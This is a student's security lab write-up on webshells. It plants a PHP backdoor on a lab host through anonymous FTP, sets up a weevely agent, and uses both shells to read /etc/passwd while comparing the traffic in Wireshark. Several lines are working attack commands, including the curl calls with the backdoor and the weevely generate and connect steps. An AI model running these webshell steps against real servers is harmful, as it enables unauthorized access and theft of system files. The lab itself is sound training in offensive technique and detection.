# Lab 8.1 - Weevely

* Note: created a week8 folder

*💡Webshells like simple-backdoor.php are effective but are not terribly stealthy.  Basic IDS/IPS systems will be able to detect "shell-like" behavior by seeing content that looks like commands, prompts and sensitive files like /etc/passwd.

## Wireshark Capture of traditional webshell
* Target pippin with a traditional webshell (one without encryption or obfuscation).  Capture a dump of /etc/passwd using Wireshark on your wg0 interface.

### Deliverable 1. Provide a screenshot that shows the relevant tcp stream similar to the one below.  Create a capture filter on port 80 when you do so.
* open terminal
```
curl 'http://10.0.5.25/upload/simple-backdoor.php?cmd=cat+/etc/passwd'
```
<img width="703" alt="Deliverable 1a" src="https://user-images.githubusercontent.com/60114072/199260595-5e2f4c24-a0fc-4f34-8e45-506de0a7cb57.png">
* Open wireshark
  * select wg0 and capture using port 80, start the packet capture
  * Go back to terminal and rerun the curl command ```curl 'http://10.0.5.25/upload/simple-backdoor.php?cmd=cat+/etc/passwd'```
  * go to the filter bar and type ```tcp.stream eq 0```
<img width="1191" alt="Deliverable 1b" src="https://user-images.githubusercontent.com/60114072/199262811-c61746f9-9b83-4f35-977c-8620dca1d6d6.png">
  * Right click on the packet above, select follow, select tcp stream
* Deliverable 1: 
<img width="804" alt="Deliverable 1" src="https://user-images.githubusercontent.com/60114072/199263181-a4b2eaf4-20c9-4879-85d1-28ed1e5dfb61.png">

### Deliverable 2.  Investigate weevely (a tool in kali).  Create a php agent that is uniquely named, upload the agent to pippin and carry on a session similar to the one shown in the screenshot.  Provide a screenshot of your session
* To generate a weevely agent: weevely generate [password] [path for agent to be saved] 
* I had to redo this part to get everything to work for some reason, I also redid the curl command ```curl 'http://10.0.5.25/upload/sarah-backdoor2.php?cmd=cat+/etc/passwd'``` but I'm not sure if that helped.
```
cd week8
cp /usr/share/webshells/php/simple-backdoor.php .
mv simple-backdoor.php sarah-backdoor2.php
ftp -i 10.0.5.25 (user=anonymous, no pass)
ftp> cd upload
ftp> put sarah-backdoor2.php
ls
exit

weevely generate pass /home/champuser/week8/sarah-backdoor2.php
weevely http://10.0.5.25/upload/sarah-backdoor2.php pass
* inside weevly, do the following
id
whoami
```
* Deliverable 2: 
<img width="770" alt="Deliverable 2" src="https://user-images.githubusercontent.com/60114072/200014005-f53763fc-38e5-40f1-aedf-7a146e859ee5.png">

### Deliverable 3.  Provide a screenshot similar to the one below that displays the encoded tcp stream from a weevely dump of /etc/passwd.  Make sure to use a capture filter of port 80, to limit traffic.
* Open wireshark
  * select wg0 and capture using port 80, start the packet capture
  * Go back to terminal, in weevely run the following command ```cat /etc/password```
  * go to the filter bar and type ```tcp.stream eq 1```
<img width="1202" alt="Deliverable 3a" src="https://user-images.githubusercontent.com/60114072/200015955-aec36b3e-c6b4-4a86-b5f7-f6e087153546.png">

  * Right click on the packet above, select follow, select tcp stream
* Deliverable 3: 
<img width="1200" alt="Deliverable 3" src="https://user-images.githubusercontent.com/60114072/200016475-b2242a5d-567a-4dd2-9476-7858b64fd38b.png">

# Reflection
This lab was pretty easy, I liked using weevely, it was simpler than using all those + signs. The only problem I had was that weevely would not work at first, I had to redo the steps from deliverble 2 twice, I also redid the curl command ```curl 'http://10.0.5.25/upload/sarah-backdoor2.php?cmd=cat+/etc/passwd'``` but I'm not sure if that helped.



